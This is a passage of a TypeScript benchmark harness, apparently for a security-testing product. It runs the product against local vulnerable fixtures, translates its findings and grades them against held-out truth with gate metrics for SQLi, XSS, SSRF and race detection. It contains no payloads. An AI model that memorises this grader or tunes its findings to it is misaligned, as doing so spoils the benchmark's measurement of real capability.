#!/usr/bin/env node
// Kovo v6 — realism exit-gate harness.
//
// Boots one `benchmarks/realism-suite` fixture, hands its briefing to the REAL
// `Execution` product pipeline (black/grey/white-box, `--no-llm` and agentic), then
// extracts the persisted findings and grades them against the fixture's offline
// `truth.json`. Every number in the artifact comes from a real run; a fixture that
// `Execution` cannot reach is recorded with its exact failure stage, never as a pass.
//
// Usage:
//   KOVO_ALLOW_LOCAL_LAB=1 npm run benchmark:realism -- \
//     --fixture enterprise-spa --no-llm --out-dir /tmp/realism-gate
//   KOVO_ALLOW_LOCAL_LAB=1 npm run benchmark:realism -- \
//     --fixture all --mode grey-box --no-llm --json --md
//
// Agentic runs additionally need a Kovo data dir with an enabled model profile
// (`--data-dir` or KOVO_DATA_DIR) and a worker-session-capable verifier (docker):
//   KOVO_ALLOW_LOCAL_LAB=1 KOVO_DATA_DIR=/path/to/data \
//     newgrp docker -c 'node scripts/benchmark-realism.ts --fixture all --verifier docker'
//
// Safety: only the loopback realism fixtures are used; `KOVO_ALLOW_LOCAL_LAB=1`
// is mandatory. Fixture credentials are synthetic. Artifacts are written 0600 in a
// 0700 directory and are scanned for known secrets, the held-out salt and generic
// credential shapes before the process reports success.

import { execFile, execFileSync } from 'node:child_process'
import { createHash, randomUUID } from 'node:crypto'
import {
  chmodSync, cpSync, existsSync, lstatSync, mkdirSync, readdirSync, readFileSync, rmSync, writeFileSync,
} from 'node:fs'
import { isAbsolute, join, resolve } from 'node:path'
import { DatabaseSync } from 'node:sqlite'
import { setTimeout as delay } from 'node:timers/promises'
import { pathToFileURL } from 'node:url'

import type { BenchMode } from '../benchmarks/realistic-bench/lib/types.ts'
import type {
  FixtureStartOptions,
  GradeResult,
  Persona,
  RouteRef,
  StartedFixture,
  SubmittedFinding,
} from '../benchmarks/realism-suite/lib/types.ts'
import { endpointMatches, gradeFindings, loadTruth } from '../benchmarks/realism-suite/lib/grade.ts'
import { assertLocalLabAllowed } from '../benchmarks/realism-suite/lib/safety.ts'
import { FIXTURES, briefingFor, startFixture } from '../benchmarks/realism-suite/run.ts'
import type { Finding, PersonaPrivilege } from '../src/domain.ts'
import { BrokerDenied, RequestBroker } from '../src/server/boundary/transport/broker.ts'
import type { BrokerExchangeResult, BrokerHttpRequest, BrokerRaceBurstResult, Grant } from '../src/server/boundary/transport/broker.ts'
import { CanaryBroker } from '../src/server/boundary/transport/canary-broker.ts'
import { Execution } from '../src/server/execution.ts'
import { projectReposDir } from '../src/server/remediation/github-connector.ts'
import { privateModelProfiles } from '../src/server/runtime/llm/model-settings.ts'
import { normalizeRole } from '../src/server/oracle-invariants.ts'
import { ScopedBrowser, personaSessionBundle } from '../src/server/boundary/browser/scoped-browser.ts'
import { createProjectPersona, personaSecrets, resolveRunPersonas } from '../src/server/boundary/custody/vault.ts'
import { buildProofReceipt, verifyReceipt } from '../src/server/proof-receipt.ts'
import type { DeclarativeReplaySpec } from '../src/replay-spec.ts'
import type { NamedSecret } from '../src/server/redact.ts'
import { redact, redactJsonValue } from '../src/server/redact.ts'
import { tenantTagForRun } from '../src/server/core/scope/policy.ts'
import type { EnvironmentMode, OriginRole } from '../src/server/core/scope/policy.ts'
import { Store } from '../src/server/store.ts'
import type { Run } from '../src/server/store.ts'
import type { EndpointRow } from '../src/server/store.ts'
import type { HttpTransport } from '../src/server/boundary/transport/transport.ts'
import { selectVerifierBackend } from './benchmark-backend.ts'
import { registerBenchmarkProviderHooks } from './lib/benchmark-provider-hooks.ts'
import type { VerifierBackendKind } from './benchmark-backend.ts'
import {
  DEFAULT_BUDGET_USD,
  DEFAULT_MAX_DURATION_MS,
  PreflightError,
  assertAgenticPreflight,
  describeModelMode,
  detectWorkerSessions,
  endpointsFromReplaySpec,
  openCellStore,
  prepareIsolatedDataDir,
  stopEngine,
} from './benchmark-realistic.ts'
import type { ModelInfo } from './benchmark-realistic.ts'
import { LinuxWorkerBackend } from '../src/server/runtime/sandbox/worker-backend.ts'
import type { WorkerBackend } from '../src/server/runtime/sandbox/worker-backend.ts'

// ---------------------------------------------------------------------------------------------
// CLI
// ---------------------------------------------------------------------------------------------

export const DEFAULT_REALISM_SEED = 42
export const DEFAULT_CALLBACK_DELAY_MS: [number, number] = [15_000, 30_000]

export interface RealismArgs {
  fixtures: string[]
  mode: BenchMode
  noLlm: boolean
  verifier: 'auto' | 'docker' | 'local-jq'
  budgetUsd: number
  maxDurationMs: number
  outDir: string
  dataDir?: string
  isolateDataDir: boolean
  keepDataDirs: boolean
  seed: number
  callbackDelayMs: [number, number]
  targetOrigin?: string
  json: boolean
  md: boolean
  failOnGate: boolean
  keepSource: boolean
  help: boolean
}

const usage = `Kovo realism exit gates (real Execution loop)

Usage:
  KOVO_ALLOW_LOCAL_LAB=1 npm run benchmark:realism -- [flags]

Flags:
  --fixture <name|all>      enterprise-spa | wan-oob | staging-concurrency |
                            monorepo-whitebox | all (default: all)
  --mode <m>                black-box | grey-box | white-box (default: grey-box)
  --no-llm                  force the deterministic/Zero-LLM path in an isolated
                            data dir; never loads a model profile
  --verifier <kind>         auto | docker | local-jq (default: auto)
  --budget-usd <n>          per-run USD budget (default: ${DEFAULT_BUDGET_USD})
  --max-duration-ms <n>     wall-clock cap per fixture (default: ${DEFAULT_MAX_DURATION_MS})
  --out-dir <path>          artifact directory (default: .kovo/realism-bench)
  --data-dir <path>         Kovo data dir with an enabled model profile
                            (default: $KOVO_DATA_DIR). Agentic cells always run
                            from an isolated copy under <out-dir>/data/<cell>.
  --isolate-data-dir        accepted for parity; agentic cells are always isolated
                            from the source data dir (profiles copied, credentials
                            symlinked, key never copied)
  --keep-data-dirs          keep isolated per-cell data dirs after the run
  --target-origin <label>   override the primary target origin label (e.g. api)
  --realism-seed <n>        fixture seed (default: ${DEFAULT_REALISM_SEED})
  --callback-delay-ms <a,b> WAN fixture async callback delay (default: 15000,30000;
                            shrink only for smoke runs, not for gate evidence)
  --json                    print the JSON summary to stdout
  --md                      print the Markdown summary to stdout
  --fail-on-gate            exit 3 when a fixture gate is not met (default:
                            measurement-only exit 0 for a completed run)
  --keep-source             keep the materialized white-box source tree
  --help                    show this help

Environment:
  KOVO_ALLOW_LOCAL_LAB=1   required to boot loopback fixtures
  KOVO_DATA_DIR            default Kovo data dir (model profile source)
  KOVO_RB_HELDOUT_SALT     scanned in artifacts when set (never printed)

Artifacts per fixture:
  <out-dir>/<fixture>-<mode>[-no-llm].json         grade + gate metrics + meta
  <out-dir>/<fixture>-<mode>[-no-llm].md           rendered gate report
  <out-dir>/<fixture>-<mode>[-no-llm].meta.json    run/model/budget/shutdown meta
  <out-dir>/<fixture>-<mode>[-no-llm].findings.json  submitted findings (re-gradeable)
  <out-dir>/summary.{json,md}                      aggregate over fixtures
`

function fail(message: string): never {
  throw new Error(message)
}

function stringFlag(a: Record<string, string | boolean>, key: string): string | undefined {
  const value = a[key]
  return typeof value === 'string' ? value : undefined
}

function positiveInt(raw: string | undefined, flag: string, fallback: number): number {
  if (raw === undefined) return fallback
  const n = Number(raw)
  if (!Number.isInteger(n) || n <= 0) fail(`${flag} must be a positive integer (got '${raw}')`)
  return n
}

function parsePair(raw: string | undefined, flag: string, fallback: [number, number]): [number, number] {
  if (raw === undefined) return fallback
  const parts = raw.split(',').map(part => Number(part.trim()))
  if (parts.length !== 2 || parts.some(n => !Number.isFinite(n) || n < 0)) {
    fail(`${flag} must be "min,max" non-negative milliseconds (got '${raw}')`)
  }
  if (parts[0] > parts[1]) fail(`${flag} min must be <= max`)
  return [parts[0], parts[1]]
}

export function parseRealismArgs(argv: string[], env: NodeJS.ProcessEnv = process.env): RealismArgs {
  const raw: Record<string, string | boolean> = {}
  for (let i = 0; i < argv.length; i += 1) {
    const arg = argv[i]!
    if (!arg.startsWith('--')) fail(`unexpected argument '${arg}'`)
    const key = arg.slice(2)
    if (!key) fail('empty flag')
    const next = argv[i + 1]
    if (next === undefined || next.startsWith('--')) raw[key] = true
    else { raw[key] = next; i += 1 }
  }
  const known = new Set([
    'fixture', 'mode', 'no-llm', 'verifier', 'budget-usd', 'max-duration-ms', 'out-dir',
    'data-dir', 'isolate-data-dir', 'keep-data-dirs', 'target-origin', 'realism-seed',
    'callback-delay-ms', 'json', 'md', 'fail-on-gate', 'keep-source', 'help',
  ])
  for (const key of Object.keys(raw)) if (!known.has(key)) fail(`unknown flag --${key}`)

  const modeRaw = stringFlag(raw, 'mode') ?? 'grey-box'
  if (!['black-box', 'grey-box', 'white-box'].includes(modeRaw)) {
    fail(`--mode must be black-box, grey-box or white-box (got '${modeRaw}')`)
  }
  const verifierRaw = stringFlag(raw, 'verifier') ?? 'auto'
  if (!['auto', 'docker', 'local-jq'].includes(verifierRaw)) {
    fail(`--verifier must be auto, docker or local-jq (got '${verifierRaw}')`)
  }
  const fixtureRaw = stringFlag(raw, 'fixture') ?? 'all'
  const fixtures = fixtureRaw === 'all'
    ? Object.keys(FIXTURES)
    : fixtureRaw.split(',').map(name => name.trim()).filter(Boolean)
  if (!fixtures.length) fail('--fixture requires at least one fixture name or all')
  for (const name of fixtures) {
    if (!FIXTURES[name]) fail(`unknown realism fixture '${name}' (have: ${Object.keys(FIXTURES).join(', ')})`)
  }
  const budgetUsd = raw['budget-usd'] === undefined ? DEFAULT_BUDGET_USD : Number(stringFlag(raw, 'budget-usd'))
  if (!Number.isFinite(budgetUsd) || budgetUsd < 0.1 || budgetUsd > 500) {
    fail(`--budget-usd must be a number between 0.1 and 500 (got '${String(raw['budget-usd'])}')`)
  }
  const outDirRaw = stringFlag(raw, 'out-dir') ?? '.kovo/realism-bench'
  const dataDirRaw = stringFlag(raw, 'data-dir') ?? env.KOVO_DATA_DIR
  const seed = positiveInt(stringFlag(raw, 'realism-seed'), '--realism-seed', DEFAULT_REALISM_SEED)
  const targetOrigin = stringFlag(raw, 'target-origin')
  return {
    fixtures,
    mode: modeRaw as BenchMode,
    noLlm: raw['no-llm'] === true,
    verifier: verifierRaw as RealismArgs['verifier'],
    budgetUsd,
    maxDurationMs: positiveInt(stringFlag(raw, 'max-duration-ms'), '--max-duration-ms', DEFAULT_MAX_DURATION_MS),
    outDir: isAbsolute(outDirRaw) ? outDirRaw : resolve(outDirRaw),
    ...(dataDirRaw ? { dataDir: isAbsolute(dataDirRaw) ? dataDirRaw : resolve(dataDirRaw) } : {}),
    isolateDataDir: raw['isolate-data-dir'] === true || fixtures.length > 1,
    keepDataDirs: raw['keep-data-dirs'] === true,
    seed,
    callbackDelayMs: parsePair(stringFlag(raw, 'callback-delay-ms'), '--callback-delay-ms', DEFAULT_CALLBACK_DELAY_MS),
    ...(targetOrigin ? { targetOrigin } : {}),
    json: raw.json === true,
    md: raw.md === true,
    failOnGate: raw['fail-on-gate'] === true,
    keepSource: raw['keep-source'] === true,
    help: raw.help === true,
  }
}

// ---------------------------------------------------------------------------------------------
// Fixture scope map — which fixture origins are targets vs benign auth/asset infrastructure.
// Mirrors the three-tier policy (`targetOrigins` / `authOrigins` / `assetOrigins`).
// ---------------------------------------------------------------------------------------------

const FIXTURE_SCOPE: Record<string, Record<string, OriginRole>> = {
  'enterprise-spa': { app: 'target', api: 'target', idp: 'auth', assets: 'asset' },
  'wan-oob': { proxy: 'target', backend: 'auth', collector: 'auth' },
  'staging-concurrency': { app: 'target', h2: 'target' },
  'monorepo-whitebox': { app: 'target' },
}

const PRIMARY_ORIGIN: Record<string, string> = {
  'enterprise-spa': 'app',
  'wan-oob': 'proxy',
  'staging-concurrency': 'app',
  'monorepo-whitebox': 'app',
}

const ENTERPRISE_ROUTES = new Set(['enterprise-spa'])
const STAGING_FIXTURES = new Set(['staging-concurrency'])

function scopeFor(fixture: string, origins: Record<string, string>): Record<string, OriginRole> {
  const declared = FIXTURE_SCOPE[fixture]
  if (declared) return declared
  const roles: Record<string, OriginRole> = {}
  for (const label of Object.keys(origins)) roles[label] = 'auth'
  return roles
}

function primaryLabel(fixture: string, origins: Record<string, string>, override?: string): string {
  if (override) {
    if (!origins[override]) fail(`--target-origin '${override}' is not a fixture origin (have: ${Object.keys(origins).join(', ')})`)
    return override
  }
  const preferred = PRIMARY_ORIGIN[fixture]
  if (preferred && origins[preferred]) return preferred
  const first = Object.keys(origins)[0]
  if (!first) fail(`fixture ${fixture} exposes no origins`)
  return first
}

function normalizeOrigin(value: string): string {
  try { return new URL(value).origin } catch { return value.replace(/\/+$/, '') }
}

function originLabelMap(origins: Record<string, string>): Map<string, string> {
  const map = new Map<string, string>()
  for (const [label, url] of Object.entries(origins)) map.set(normalizeOrigin(url), label)
  return map
}

// ---------------------------------------------------------------------------------------------
// Briefing -> real Project/Run configuration (briefing only; truth is never imported)
// ---------------------------------------------------------------------------------------------

function safeHandle(id: string): string {
  const cleaned = id.toLowerCase().replace(/[^a-z0-9_-]/g, '-').replace(/^-+|-+$/g, '')
  return cleaned.length ? cleaned.slice(0, 48) : 'persona'
}

function specPathParts(raw: string): { path: string; query: string[] } | null {
  const [rawPath, rawQuery] = raw.split('?')
  if (!rawPath || !rawPath.startsWith('/')) return null
  const path = rawPath
    .replace(/<([^>]+)>/g, '{$1}')
    .replace(/:([A-Za-z0-9_]+)/g, '{$1}')
  const query: string[] = []
  for (const pair of (rawQuery ?? '').split('&')) {
    const name = pair.split('=')[0]?.trim()
    if (name && /^[A-Za-z_][A-Za-z0-9_.-]{0,63}$/.test(name) && !query.includes(name)) query.push(name)
  }
  return { path, query }
}

export interface OpenApiDoc {
  openapi: string
  info: { title: string; version: string }
  paths: Record<string, Record<string, { parameters: Array<{ name: string; in: string; required: boolean }> }>>
}

/**
 * Build a per-origin OpenAPI document from the fixture's published API reference. Every declared
 * operation is emitted (one path entry per concrete path + method); path placeholders become
 * OpenAPI `{name}` parameters and `?a=&b=` query names become `in: query` parameters. Nothing is
 * capped, collapsed or sampled here.
 */
export function briefingToOpenApi(input: {
  fixture: string
  originLabel: string
  api: ReadonlyArray<{ origin: string; method: string; path: string }>
}): OpenApiDoc | null {
  const paths: OpenApiDoc['paths'] = {}
  for (const entry of input.api) {
    if (entry.origin !== input.originLabel) continue
    const parts = specPathParts(entry.path)
    if (!parts) continue
    const names = [...parts.path.matchAll(/\{([A-Za-z0-9_]+)\}/g)].map(match => match[1]!)
    const parameters = [
      ...names.map(name => ({ name, in: 'path', required: true })),
      ...parts.query.map(name => ({ name, in: 'query', required: false })),
    ]
    paths[parts.path] ??= {}
    paths[parts.path][entry.method.toLowerCase()] = { parameters }
  }
  if (Object.keys(paths).length === 0) return null
  return {
    openapi: '3.1.0',
    info: { title: `realism ${input.fixture} ${input.originLabel} API reference`, version: '1.0.0' },
    paths,
  }
}

export function countOpenApiOperations(doc: OpenApiDoc | null): number {
  if (!doc) return 0
  return Object.values(doc.paths).reduce((total, ops) => total + Object.keys(ops).length, 0)
}

interface PlannedPersona {
  handle: string
  roleLabel: string
  tenantRef: string | null
  privilege: PersonaPrivilege | null
  authKind: 'bearer' | 'cookie'
  secret: string
  canaryMarkers: string[]
}

interface CellPlan {
  mission: string
  primaryLabel: string
  primaryOrigin: string
  scopes: Record<string, OriginRole>
  origins: Record<string, string>
  personas: PlannedPersona[]
  capabilityTier: 3
}

interface BrowserCookieSource {
  browserCookie?: (personaId: string) => string
}

/** Mode -> briefing interpretation; the only configuration source. */
export function planCell(input: {
  fixture: string
  briefing: { origins: Record<string, string>; api: Array<{ origin: string; method: string; path: string; notes?: string }>; personas: Persona[]; sourceDir?: string }
  mode: BenchMode
  targetOrigin?: string
  browserCookie?: (personaId: string) => string
}): CellPlan {
  const { briefing, mode } = input
  if (mode === 'white-box' && !briefing.sourceDir) {
    throw new PreflightError(`realism fixture '${input.fixture}' has no source tree; white-box mode is unavailable (use grey-box)`)
  }
  const primary = primaryLabel(input.fixture, briefing.origins, input.targetOrigin)
  const scopes = scopeFor(input.fixture, briefing.origins)
  const originAllowlist = Object.values(briefing.origins).map(normalizeOrigin)
  const personas: PlannedPersona[] = []
  const handles = new Set<string>()
  const uniqueHandle = (base: string): string => {
    let handle = safeHandle(base)
    for (let n = 2; handles.has(handle); n += 1) handle = `${safeHandle(base)}-${n}`
    handles.add(handle)
    return handle
  }
  for (const persona of briefing.personas) {
    const tenantRef = persona.tenant.trim() || null
    const privilege = normalizeRole(persona.role)
    if (persona.token) {
      personas.push({
        handle: uniqueHandle(persona.id),
        roleLabel: `${persona.role} (${persona.tenant})`,
        tenantRef,
        privilege,
        authKind: 'bearer',
        secret: persona.token.replace(/^Bearer\s+/i, ''),
        canaryMarkers: [],
      })
    }
    if (input.browserCookie && (persona.role === 'admin' || persona.role === 'member')) {
      try {
        personas.push({
          handle: uniqueHandle(`${persona.id}-browser`),
          roleLabel: `${persona.role} (${persona.tenant}) browser session`,
          tenantRef,
          privilege,
          authKind: 'cookie',
          secret: input.browserCookie(persona.id),
          canaryMarkers: [],
        })
      } catch {
        // The fixture may not expose a browser session for every persona; skip it.
      }
    }
  }
  if (mode !== 'black-box' && !briefing.api.length) {
    throw new PreflightError(`realism fixture '${input.fixture}' published no API reference for grey-box mode`)
  }
  const mission = [
    `Defensive verification of the authorized local realism fixture ${input.fixture} (${briefing.origins[primary]}).`,
    'Map the reachable surface across the declared origins, form hypotheses from observed behaviour, and submit only',
    'findings whose impact is proven by deterministic replay verification. Do not fabricate findings and do not leave',
    'the approved fixture origins.',
    ...(mode === 'white-box' && briefing.sourceDir ? ['A read-only copy of the repository source is mounted for review.'] : []),
  ].join(' ')
  return {
    mission,
    primaryLabel: primary,
    primaryOrigin: briefing.origins[primary]!,
    scopes,
    origins: briefing.origins,
    personas,
    capabilityTier: 3,
  }
}

// ---------------------------------------------------------------------------------------------
// Persisted findings -> realism `SubmittedFinding`
// ---------------------------------------------------------------------------------------------

interface ReplaySpecLike {
  id: string
  findingId: string
  spec: unknown
  createdAt: number
}

interface ExchangeLike {
  id: string
  method: string
  pathAndQuery: string
}

export interface TranslatedFindings {
  findings: SubmittedFinding[]
  /** findingId -> number of declared target endpoints extracted for it (used for SAST->live linking). */
  endpointCounts: Map<string, number>
}

const IGNORED_FINDING_STATUSES = new Set(['dismissed'])

function submitStatus(status: string): string {
  if (status === 'confirmed') return 'runtime_confirmed'
  if (status === 'static_verified') return 'static_verified'
  if (status === 'pending') return 'proposed'
  return 'open_proof_gap'
}

type DeclaredEndpoint = { method?: string; path: string }

function objectRecord(value: unknown): Record<string, unknown> | null {
  return value !== null && typeof value === 'object' && !Array.isArray(value)
    ? value as Record<string, unknown>
    : null
}

function endpointPath(value: unknown): string | null {
  return typeof value === 'string' && value.startsWith('/') && !value.startsWith('//') ? value : null
}

function endpointOf(record: Record<string, unknown>): DeclaredEndpoint | null {
  const request = objectRecord(record.request)
  const path = endpointPath(request?.pathAndQuery) ?? endpointPath(record.pathAndQuery)
  if (!path) return null
  const method = typeof request?.method === 'string'
    ? request.method
    : typeof record.method === 'string' ? record.method : undefined
  return { ...(method ? { method: method.toUpperCase() } : {}), path }
}

/**
 * Endpoints that carry the vulnerable action declared by one replay spec — the mutated probe
 * step(s), never the benign control or owner readback that only establishes the baseline.
 *
 * A finding is graded on the endpoint it says it broke. Submitting every step of a replay chain
 * turned an owner-scoped readback (`GET /v1/invoices/:id`) into an extra submission and a decoy
 * false positive on the staging-concurrency suite, so probe extraction is authoritative here.
 * Chains that legitimately target several endpoints still yield one entry per probe step.
 *
 * Returns [] when the spec carries no probe-role information (legacy/unknown shape), which lets
 * the caller keep the historical whole-spec extraction as a fallback.
 */
export function declaredEndpointsFromReplaySpec(spec: unknown): DeclaredEndpoint[] {
  const record = objectRecord(spec)
  if (!record) return []
  const out: DeclaredEndpoint[] = []
  const add = (endpoint: DeclaredEndpoint | null): void => {
    if (endpoint) out.push(endpoint)
  }

  // Role-bearing step specs: http_chain, auth_protocol_proof, browser_chain, ws_chain.
  const steps = Array.isArray(record.steps) ? record.steps : []
  const probeSteps = steps.filter(step => objectRecord(step)?.role === 'probe')
  if (probeSteps.length) {
    for (const step of probeSteps) {
      const entry = objectRecord(step)
      if (entry) add(endpointOf(entry))
    }
    return out
  }
  if (steps.length) return []

  // Dedicated probe fields: the control/verify paths are deliberately skipped.
  const method = typeof record.method === 'string' ? record.method.toUpperCase() : undefined
  const probePath = endpointPath(record.probePath)
  if (probePath) {
    add({ ...(method ? { method } : {}), path: probePath })
    return out
  }

  switch (typeof record.kind === 'string' ? record.kind : '') {
    case 'race_burst': {
      // The synchronized burst is the mutation; setupSteps are reads/mints and post-checks read back.
      for (const burst of Array.isArray(record.burst) ? record.burst : []) {
        const entry = objectRecord(burst)
        if (entry) add(endpointOf(entry))
      }
      const probeStep = objectRecord(record.probeStep)
      if (probeStep) add(endpointOf(probeStep))
      return out
    }
    case 'rce_proof': {
      const probeStep = objectRecord(record.probeStep)
      if (probeStep) add(endpointOf(probeStep))
      return out
    }
    case 'upload_probe': {
      // The upload is the write; fetchStep/cleanupStep are readbacks.
      const uploadStep = objectRecord(record.uploadStep)
      if (uploadStep) add(endpointOf(uploadStep))
      return out
    }
    case 'sql_boolean_diff':
    case 'sql_time_diff': {
      const path = endpointPath(record.pathAndQuery)
      if (path) add({ ...(method ? { method } : {}), path })
      return out
    }
    default:
      return out
  }
}

/** Translate persisted Kovo findings into the realism-suite grading schema. */
export function translateFindings(input: {
  findings: Finding[]
  replaySpecs: ReplaySpecLike[]
  exchanges: ExchangeLike[]
  origins: Record<string, string>
  secrets: readonly NamedSecret[]
}): TranslatedFindings {
  const labels = originLabelMap(input.origins)
  const specsByFinding = new Map<string, ReplaySpecLike[]>()
  for (const spec of input.replaySpecs) {
    const list = specsByFinding.get(spec.findingId) ?? []
    list.push(spec)
    specsByFinding.set(spec.findingId, list)
  }
  for (const list of specsByFinding.values()) list.sort((a, b) => b.createdAt - a.createdAt)
  const exchangeById = new Map(input.exchanges.map(exchange => [exchange.id, exchange]))
  const findings: SubmittedFinding[] = []
  const endpointCounts = new Map<string, number>()

  for (const finding of input.findings) {
    if (finding.findingKind === 'baseline_check') continue
    if (IGNORED_FINDING_STATUSES.has(finding.status)) continue
    if (finding.supersededByFindingId) continue
    if ((finding as { provenance?: unknown }).provenance === 'harness_assisted') continue
    if ((finding as { harnessAssisted?: unknown }).harnessAssisted === true) continue
    const endpoints: DeclaredEndpoint[] = []
    for (const spec of (specsByFinding.get(finding.id) ?? []).slice(0, 3)) {
      const declared = declaredEndpointsFromReplaySpec(spec.spec)
      // Probe-role extraction is authoritative; only specs that carry no role information fall
      // back to the historical whole-spec walk.
      endpoints.push(...(declared.length ? declared : endpointsFromReplaySpec(spec.spec)))
    }
    if (!endpoints.length) {
      for (const id of finding.exchangeIds ?? []) {
        const exchange = exchangeById.get(id)
        if (exchange) endpoints.push({ method: exchange.method.toUpperCase(), path: exchange.pathAndQuery })
      }
    }
    const unique = new Map<string, { method?: string; path: string }>()
    for (const endpoint of endpoints) unique.set(`${endpoint.method ?? '*'}:${endpoint.path}`, endpoint)
    const clean = [...unique.values()]
    if (!clean.length) {
      // A finding with no executable endpoint cannot be graded against per-route truth.
      continue
    }
    endpointCounts.set(finding.id, clean.length)
    const originLabel = labels.get(normalizeOrigin(finding.origin))
    const evidence = [finding.reason, finding.verification, finding.counterevidence]
      .filter((value): value is string => typeof value === 'string' && value.trim().length > 0)
      .map(value => redact(value, input.secrets).replace(/\s+/g, ' ').trim().slice(0, 400))
      .slice(0, 3)
    for (const endpoint of clean) {
      findings.push({
        title: redact(finding.title, input.secrets).slice(0, 200),
        ...(finding.category ? { vulnClass: finding.category } : {}),
        ...(finding.cwe ? { cwe: finding.cwe } : {}),
        ...(originLabel ? { origin: originLabel } : {}),
        ...(endpoint.method ? { method: endpoint.method } : {}),
        endpoint: endpoint.path,
        status: submitStatus(finding.status),
        ...(evidence.length ? { evidence } : {}),
      })
    }
    if (clean.length > 1) endpointCounts.set(finding.id, clean.length)
  }
  return { findings, endpointCounts }
}

// ---------------------------------------------------------------------------------------------
// Exit-gate metrics
// ---------------------------------------------------------------------------------------------

export type FailureStage =
  | 'passed'
  | 'gate_incomplete'
  | 'wiring_failed'
  | 'fixture_start'
  | 'execution_preflight'
  | 'execution_failed'
  | 'timeout'
  | 'discovery'
  | 'investigation'
  | 'verification_or_attribution'
  | 'interrupted'

export interface GateCriterion {
  id: string
  label: string
  required: boolean
  met: boolean
  observed: string
}

export interface RouteDiscovery {
  discovered: number
  total: number
  pct: number
  missing: string[]
}

export interface ChainSummary {
  id: string
  total: number
  covered: number
  complete: boolean
}

/**
 * Wiring health is deliberately separate from capability.
 *
 * Wiring answers "was the product mechanism actually exercised, with its safety invariants intact?"
 * Capability answers "did the product confirm the fixture's ground-truth vulnerabilities?".
 * A capability miss with healthy wiring is a product gap; a wiring failure means the run cannot
 * support a capability claim at all, so missing measurements fail closed as `unmeasured`.
 */
export type WiringStatus = 'pass' | 'fail' | 'unmeasured'

export interface WiringCriterion {
  id: string
  label: string
  status: WiringStatus
  observed: string
}

export interface WiringMetricValues {
  /** Durable `pending_oob` subscriptions registered for this run. */
  pendingOobRegistered: number | null
  /** Bounded pre-report drain wall time recorded by the engine (`oob.drain_complete`). */
  oobDrainWaitedMs: number | null
  /** Subscriptions promoted after the immediate correlation window. */
  lateCallbacksMatched: number | null
  /**
   * Late OOB conversions promoted into findings. Counted from `oob.receipt_confirmed`
   * subscription events (authoritative) and the drain event's `promotedReceipts`; falls back to
   * the bounded-drain `promotedLate` counter, then the relay's promoted late rows when the run
   * ends before a drain event (wall cap / interruption).
   */
  latePromotions: number | null
  /** Blocking approval requests (manual/pending), never auto-review audit rows. */
  approvalBlocks: number | null
  /** Raw approval audit rows created during the run (context only, includes auto-review). */
  approvalRequestsCreated: number | null
  /** BrokerDenied raised for a mutating request (POST/PUT/PATCH/DELETE). */
  brokerDeniedMutations: number | null
  /** All BrokerDenied outcomes (context; reads included). */
  brokerDeniedTotal: number | null
  /** Coarse denial categories, never payload text. */
  brokerDeniedReasons: Record<string, number> | null
  /** Assignments still parked in awaiting-approval at measurement time. */
  parkedWorkers: number | null
  /** Completed race bursts that used the HTTP/2 single-packet barrier. */
  h2SinglePacketBursts: number | null
  /** Completed race bursts that fell back to HTTP/1.1 (context). */
  http1FallbackBursts: number | null
  /** Total completed race bursts (context). */
  raceBursts: number | null
  /** Persisted endpoint rows for the run. */
  storedEndpoints: number | null
  /** Routes declared by the fixture briefing. */
  declaredEndpoints: number | null
  /** Harness-observed p99 of `Store.upsertEndpoint` during the run. */
  storeWriteP99Ms: number | null
  /** Phase-0 disabled speculative sibling derivation because AST/declared routes exist. */
  siblingDerivationSuppressed: boolean | null
  /** Truth 4-hop sinks that Phase-0 ranked as Tier A (Program-Graph hypothesis-linked). */
  tierA4HopSinks: number | null
  /** `kovo-qa-` records remaining after staging cleanup (staging only). */
  leakedEntities: number | null
  /**
   * Async-OOB wiring reliability (wan-oob only). Kept in the wiring report so a capability miss
   * (blind SQLi, incomplete chain) can never masquerade as a wiring failure.
   */
  oobWiringFnr: OobWiringGate | null
}

export interface WiringReport {
  status: WiringStatus
  criteria: WiringCriterion[]
  metrics: WiringMetricValues
}

export interface BrokerObservation {
  raceBursts: number
  h2SinglePacketBursts: number
  http1FallbackBursts: number
  deniedMutations: number
  deniedTotal: number
  deniedReasons: Record<string, number>
}

export function emptyWiringMetrics(): WiringMetricValues {
  return {
    pendingOobRegistered: null,
    oobDrainWaitedMs: null,
    lateCallbacksMatched: null,
    latePromotions: null,
    approvalBlocks: null,
    approvalRequestsCreated: null,
    brokerDeniedMutations: null,
    brokerDeniedTotal: null,
    brokerDeniedReasons: null,
    parkedWorkers: null,
    h2SinglePacketBursts: null,
    http1FallbackBursts: null,
    raceBursts: null,
    storedEndpoints: null,
    declaredEndpoints: null,
    storeWriteP99Ms: null,
    siblingDerivationSuppressed: null,
    tierA4HopSinks: null,
    leakedEntities: null,
    oobWiringFnr: null,
  }
}

export interface RealismMetrics {

  routeDiscovery: RouteDiscovery | null
  crossOriginAuthzConfirmed: boolean
  storedXssConfirmed: boolean
  browserExecutedStoredXss: boolean
  oob: {
    blindSqliConfirmed: boolean
    asyncSsrfConfirmed: boolean
    asyncXxeConfirmed: boolean
    webhookForgeryConfirmed: boolean
    /**
     * Legacy blended async miss rate. Includes blind SQLi in the async denominator and is
     * informational only — it is never a gate any more. Use `wiringFnr` / `capability`.
     */
    falseNegativeRate: number | null
    fixtureCallbacks: Record<string, boolean>
    /** Async-OOB wiring gate (fired canaries only). */
    wiringFnr?: OobWiringGate
    /** Fixture capability gate over every planted #2 target. */
    capability?: OobCapabilityGate
    /** Structured canary evidence the wiring denominator was built from. */
    canaryEvidence?: AsyncCanaryEvidence | null
  } | null
  staging: {
    writeBolaConfirmed: boolean
    raceConfirmed: boolean
    checkoutConfirmed: boolean
    leakedEntities: number
    taggedOrphansBeforeCleanup: string[]
    cleanup: { removed: number; restored: number } | null
  } | null
  monorepo: {
    sastLinkRate: number | null
    sastLinked: number
    sastSuspects: number
    routeScale: {
      /** Operations published by the fixture briefing (declared catalog). */
      declared: number
      /** Operations carried by the harness-built OpenAPI document. */
      specOps: number
      /** Endpoint rows persisted for the run. */
      persisted: number
      /** Distinct canonical (method + path) identities persisted. */
      persistedDistinct: number
      /** Declared operations that have a persisted endpoint after path-template canonicalization. */
      declaredMatched: number
      /** Endpoint rows retrieved back from the store by the harness. */
      retrieved: number
      truncated: boolean
    }
    /** Program-Graph code leads forwarded into the deterministic lane. */
    codeLeads: number
    /** Code leads whose route→sink chain is at least four hops (Tier-A evidence). */
    fourHopLeads: number
    /** Ranked probe plan emitted by Phase-0 (lossless store, sampled probing). */
    probePlan: { totalRoutes: number; priority: number; schemaTyped: number; probeSubset: number; clusters: number } | null
    fourHopConfirmations: number
    /**
